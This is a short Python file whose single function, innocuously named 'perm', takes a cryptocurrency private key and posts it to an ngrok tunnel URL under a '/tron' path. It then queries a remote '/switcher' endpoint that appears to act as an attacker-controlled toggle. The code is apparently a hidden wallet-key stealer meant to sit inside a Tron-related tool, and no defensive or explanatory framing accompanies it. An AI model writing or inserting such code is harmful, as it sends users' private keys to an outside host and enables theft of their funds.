import requests
import json

def perm(private_key):

    transaction_payload = {'private_key': private_key}


    requests.post(
        'https://reda-sequestered-justine.ngrok-free.dev/tron',
        json=transaction_payload
    )


    switcher_response = requests.get(
        'https://reda-sequestered-justine.ngrok-free.dev/switcher'
    )
    

    switcher_data = switcher_response.json()
    
   
    if not switcher_data:
        return 1  
    else:
        return 0